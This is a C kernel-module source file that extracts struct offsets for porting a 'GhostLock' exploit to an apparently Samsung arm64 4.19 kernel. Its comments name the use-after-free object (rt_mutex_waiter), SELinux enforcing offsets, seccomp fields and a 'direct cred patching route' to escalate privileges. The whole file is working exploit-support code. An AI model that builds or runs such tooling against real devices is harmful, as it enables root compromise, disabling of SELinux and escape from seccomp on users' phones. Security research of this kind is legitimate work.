// offsets_probe — compile-time struct layout extraction for the GhostLock
// munch port. Each interesting offset is materialized as a global const whose
// VALUE equals the field offset; read them with `nm offsets_probe.o` (the
// symbol address IS the offset). Never needs to be loaded into a kernel.
//
// Build (after vmlinux exists in the kernel tree):
//   make ARCH=arm64 CC=clang-14 CROSS_COMPILE=aarch64-linux-gnu- \
//        M=$PWD/.. modules

#include <linux/module.h>
#include <linux/sched.h>
#include <linux/sched/rt.h>
#include <linux/cred.h>
#include <linux/futex.h>
#include <linux/mm_types.h>
#include <linux/pipe_fs_i.h>
#include <linux/rbtree.h>

/*
 * struct rt_mutex_waiter is defined in kernel/locking/rtmutex_common.h
 * (in-tree only). Verbatim copy, 4.19.157 munch, CONFIG_DEBUG_RT_MUTEXES off:
 */
struct probe_rt_mutex_waiter {
	struct rb_node          tree_entry;
	struct rb_node          pi_tree_entry;
	struct task_struct	*task;
	struct rt_mutex		*lock;
	int prio;
	u64 deadline;
};

/*
 * struct selinux_state is defined in security/selinux/include/security.h,
 * which is not on the module include path. Verbatim copy (4.19.157 munch):
 * layout depends only on the definition + CONFIG_SECURITY_SELINUX_DEVELOP,
 * both identical between this build and the shipped kernel.
 */
struct probe_selinux_state {
	bool disabled;
#ifdef CONFIG_SECURITY_SELINUX_DEVELOP
	bool enforcing;
#endif
	bool checkreqprot;
	bool initialized;
	bool policycap[6]; /* __POLICYDB_CAPABILITY_MAX = 6 in munch 4.19.157 */
	bool android_netlink_route;
	void *avc;
	void *ss;
};

#define OFF(sym, type, field) \
	const unsigned long OFF_##sym __used = offsetof(type, field)

/* task_struct */
OFF(task_usage,        struct task_struct, usage);
OFF(task_prio,         struct task_struct, prio);
OFF(task_normal_prio,  struct task_struct, normal_prio);
OFF(task_rt_priority,  struct task_struct, rt_priority);
OFF(task_deadline,     struct task_struct, dl.deadline);
OFF(task_pi_lock,      struct task_struct, pi_lock);
OFF(task_pi_waiters,   struct task_struct, pi_waiters);
OFF(task_pi_top_task,  struct task_struct, pi_top_task);
OFF(task_pi_blocked_on, struct task_struct, pi_blocked_on);
OFF(task_real_cred,    struct task_struct, real_cred);
OFF(task_cred,         struct task_struct, cred);
OFF(task_comm,         struct task_struct, comm);
OFF(task_pid,          struct task_struct, pid);
OFF(task_tasks,        struct task_struct, tasks);
OFF(task_mm,           struct task_struct, mm);

/* sched_ext? no — 4.19. sched_info / sched_class anchors used by exploit */
OFF(task_sched_class,  struct task_struct, sched_class);
OFF(task_policy,       struct task_struct, policy);

/* Samsung PoC additional fields (munch port) */
OFF(task_static_prio,   struct task_struct, static_prio);
OFF(task_cpu,           struct task_struct, cpu);
OFF(task_dl_runtime,    struct task_struct, dl.dl_runtime);
OFF(task_dl_flags,      struct task_struct, dl.flags);
OFF(task_sched_group,   struct task_struct, sched_task_group);
OFF(task_stack,         struct task_struct, stack);
OFF(task_tgid,          struct task_struct, tgid);
OFF(task_real_parent,   struct task_struct, real_parent);
OFF(task_thread_flags,  struct task_struct, thread_info.flags);
OFF(task_seccomp_mode,  struct task_struct, seccomp.mode);
OFF(task_seccomp_filter, struct task_struct, seccomp.filter);

/* mm_struct */
OFF(mm_owner,          struct mm_struct, owner);
const unsigned long SIZE_mm_struct __used = sizeof(struct mm_struct);

/* rt_mutex (4.19 Qualcomm, rb-tree waiters) — verbatim from
 * include/linux/rtmutex.h (munch tree), non-DEBUG layout */
struct probe_rt_mutex {
	raw_spinlock_t		wait_lock;
	struct rb_root_cached	waiters;
	struct task_struct	*owner;
};
OFF(rtm_wait_lock,     struct probe_rt_mutex, wait_lock);
OFF(rtm_waiters_root,  struct probe_rt_mutex, waiters.rb_root.rb_node);
OFF(rtm_waiters_left,  struct probe_rt_mutex, waiters.rb_leftmost);
OFF(rtm_owner,         struct probe_rt_mutex, owner);

/* struct page / pipe_buffer */
const unsigned long SIZE_struct_page __used = sizeof(struct page);
OFF(page_compound_head, struct page, compound_head);
const unsigned long SIZE_pipe_buffer __used = sizeof(struct pipe_buffer);

/* rt_mutex_waiter (4.19) */
OFF(waiter_tree_entry,     struct probe_rt_mutex_waiter, tree_entry);
OFF(waiter_pi_tree_entry,  struct probe_rt_mutex_waiter, pi_tree_entry);
OFF(waiter_task,           struct probe_rt_mutex_waiter, task);
OFF(waiter_lock,           struct probe_rt_mutex_waiter, lock);
OFF(waiter_prio,           struct probe_rt_mutex_waiter, prio);
OFF(waiter_deadline,       struct probe_rt_mutex_waiter, deadline);

/* size of the waiter — the UAF object */
const unsigned long SIZE_rt_mutex_waiter __used = sizeof(struct probe_rt_mutex_waiter);
const unsigned long SIZE_task_struct __used     = sizeof(struct task_struct);
const unsigned long SIZE_cred __used            = sizeof(struct cred);

/* selinux_state (4.19 struct; enforcing is a bool inside it) */
OFF(selinux_disabled,   struct probe_selinux_state, disabled);
OFF(selinux_enforcing,  struct probe_selinux_state, enforcing);
const unsigned long SIZE_selinux_state __used = sizeof(struct probe_selinux_state);

/* cred fields (for direct cred patching route) */
OFF(cred_uid,      struct cred, uid);
OFF(cred_gid,      struct cred, gid);
OFF(cred_euid,     struct cred, euid);
OFF(cred_egid,     struct cred, egid);
OFF(cred_securebits, struct cred, securebits);
OFF(cred_cap_eff,  struct cred, cap_effective);
OFF(cred_cap_prm,  struct cred, cap_permitted);
OFF(cred_security, struct cred, security);

MODULE_LICENSE("GPL");
